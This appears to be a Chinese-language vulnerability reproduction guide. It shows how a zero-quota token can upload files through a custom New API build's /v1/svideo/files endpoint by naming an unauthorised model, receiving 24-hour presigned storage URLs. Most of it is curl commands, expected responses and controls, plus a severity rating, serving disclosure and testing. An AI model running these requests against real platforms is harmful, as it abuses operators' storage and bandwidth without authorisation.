# New API 定制构建 /v1/svideo/files 上传端点：缺模型授权 + 缺配额/计费闸门

入口：`POST https://<api-host>/v1/svideo/files`（同一处理器亦可用 `/v1/seedance/files`）
请求头：`Authorization: Bearer sk-...`（TokenAuth）、`X-New-Api-Version: v1.0.0-rc.41-ntapi-canvas-video-tools1`
请求体：`multipart/form-data`，两个字段 `model`（字符串）与 `file`（文件）

## 1. 前置条件

- 一个任意已注册账号自建的 sk- 令牌（**wallet quota=0 亦可**；匿名请求返回 401）。
- 本机准备自带的小文件：如 69B 1x1 RGB PNG、1123B 纯静态 SVG（用于类型白名单对照）。
- 全程 `curl --noproxy '*'` 直连；本机代理会返回代理页/TLS 重置，造成假阴性。

## 2. 判定流程（5 步，顺序不要乱）

### 步骤 1｜建立「该令牌被授权的模型集合」基线

```bash
curl -sS --noproxy '*' -H "Authorization: Bearer $TOKEN" \
     -H 'Accept: application/json' \
     "https://$HOST/v1/models" -o models.json
grep -c '<CANDIDATE_MODEL>' models.json   # 期望 0：该模型对本令牌不可见
```

同时确认该模型名存在于公开定价表（`/api/pricing`），以排除「模型根本不存在」：

```bash
curl -sS --noproxy '*' "https://$HOST/api/pricing" | grep -c '<CANDIDATE_MODEL>'
```

本次实测：`/v1/models` 返回 43 个模型、候选模型 `MiniMax-H3` 出现 0 次，而 `/api/pricing` 的 44 条中有它。

### 步骤 2｜用不可见、且非本端点业务类型的模型名上传（核心阳性）

```bash
curl -sS --noproxy '*' -D - -w '\n%{http_code} %{size_download}\n' \
  -H "Authorization: Bearer $TOKEN" \
  -F 'model=<CANDIDATE_MODEL>' \
  -F 'file=@own.png;type=image/png' \
  "https://$HOST/v1/svideo/files"
```

判定成立的回显（HTTP 200，约 413B）：

```json
{"url":"https://<bucket>.cos.<region>.myqcloud.com/input/openapi/<sha256-of-content>.png?q-sign-algorithm=sha1&q-ak=<REDACTED>&q-sign-time=<now>%3B<now+86400>&q-signature=<REDACTED>"}
```

要点：
- 对象键 = **文件内容的 sha256**，不是随机名，也与 model 无关（跨模型同内容对象键完全一致）。
- URL 是厂商自有桶的 **24h 预签名**（`q-sign-time` 两段相差 86400s）。
- 钱包 quota=0 的令牌仍 200，全程无额度/计费/配额相关错误。

### 步骤 3｜阴性对照 A：未知 model / 空 model → 存在性校验（同一错误分支）

```bash
# 3a 未知 model
curl -sS --noproxy '*' -o a.json -w '%{http_code}\n' \
  -H "Authorization: Bearer $TOKEN" \
  -F 'model=Svideo-9.9-nx-<rand>-zz' -F 'file=@own.png;type=image/png' \
  "https://$HOST/v1/svideo/files"

# 3b 空 model
curl -sS --noproxy '*' -o b.json -w '%{http_code}\n' \
  -H "Authorization: Bearer $TOKEN" \
  -F 'model=' -F 'file=@own.png;type=image/png' \
  "https://$HOST/v1/svideo/files"

md5sum a.json b.json   # 期望两者完全相同
```

回显（HTTP 400，90B）：

```json
{"error":{"message":"Select a model provided by Seedance","type":"seedance_upload_error"}}
```

→ 说明服务端**确有模型目录存在性校验**，因此问题不是「完全无校验」，而是**只查存在性、不查授权**。同时两个分支逐字节相同 ⇒ 该错误不可作为枚举目录内模型名的 oracle。

### 步骤 4｜阴性对照 B：内容类型白名单真实生效

```bash
curl -sS --noproxy '*' -w '\n%{http_code} %{size_download}\n' \
  -H "Authorization: Bearer $TOKEN" \
  -F 'model=<VALID_VIDEO_MODEL>' \
  -F 'file=@own.svg;type=image/svg+xml' \
  "https://$HOST/v1/svideo/files"
```

回显（HTTP 415，105B）：

```json
{"error":{"message":"Reference file must be PNG, JPEG, WebP, MP4 or WAV","type":"seedance_upload_error"}}
```

→ 影响面**不包含**在厂商桶下托管 SVG/HTML 这类活动内容，只剩「免费占用存储与带宽 + 托管五类媒体」。

### 步骤 5｜阳性对照：合法模型 + 同内容 → 200 且对象键相同

```bash
curl -sS --noproxy '*' -H "Authorization: Bearer $TOKEN" \
  -F 'model=<VALID_VIDEO_MODEL>' -F 'file=@own.png;type=image/png' \
  "https://$HOST/v1/svideo/files"
```

若返回的对象键与步骤 2 完全一致（仅签名时间不同），即证明 **model 不参与存储路径**，只作为 name 存在性闸门。

## 3. 判据总结

| 现象 | 结论 |
|---|---|
| 不可见模型 + PNG → 200 + COS 预签名 URL | 缺失模型授权 + 缺失配额/计费闸门，成立 |
| 未知/空 model → 400 同一响应体 | 存在性校验存在，但非授权校验 |
| SVG → 415 | 类型白名单有效，影响面受限 |
| 同内容不同模型 → 同一对象键 | model 仅为 name 存在性闸门，不进入存储路径 |

## 4. 影响与定级

- 影响：任何注册账号（含 wallet quota=0）可按约 30 次/分 × 单文件 ≤50MiB 的速率无限写入平台对象存储与带宽，并取得 24h 有效预签名 URL；可在厂商自有桶下托管任意 PNG/JPEG/WebP/MP4/WAV。
- 定级 low 的理由：需先注册/持有效令牌；单文件 ≤50MiB；媒体类型受限；预签名 24h 过期。
- 若对象桶无生命周期清理策略（存储无限增长、账单持续累积），可上调 medium。

## 5. 常见失败原因

- **401**：没带 `Authorization: Bearer sk-...`，该端点要求 TokenAuth。
- **400 Select a model provided by Seedance**：模型名不在平台目录；换一个 `/api/pricing` 里存在但 `/v1/models` 对本令牌不可见的名字。
- **415**：文件不是 PNG/JPEG/WebP/MP4/WAV，或文件名/Content-Type 与实际内容不符。
- **拿到代理页 / TLS EOF**：漏了 `--noproxy '*'`，会被误判为接口不存在。

## 6. 备注

- 同产品另一条线（New API 未授权面枚举清单、SSRF、TokenAuthReadOnly、zstd 解压）见知识库同组条目，可配合做同类目标的横向排查。
- 复现产物（原始请求/响应、探针脚本）按任务目录归档，建议保留 400/415/200 三类回显各一份作为对照证据。
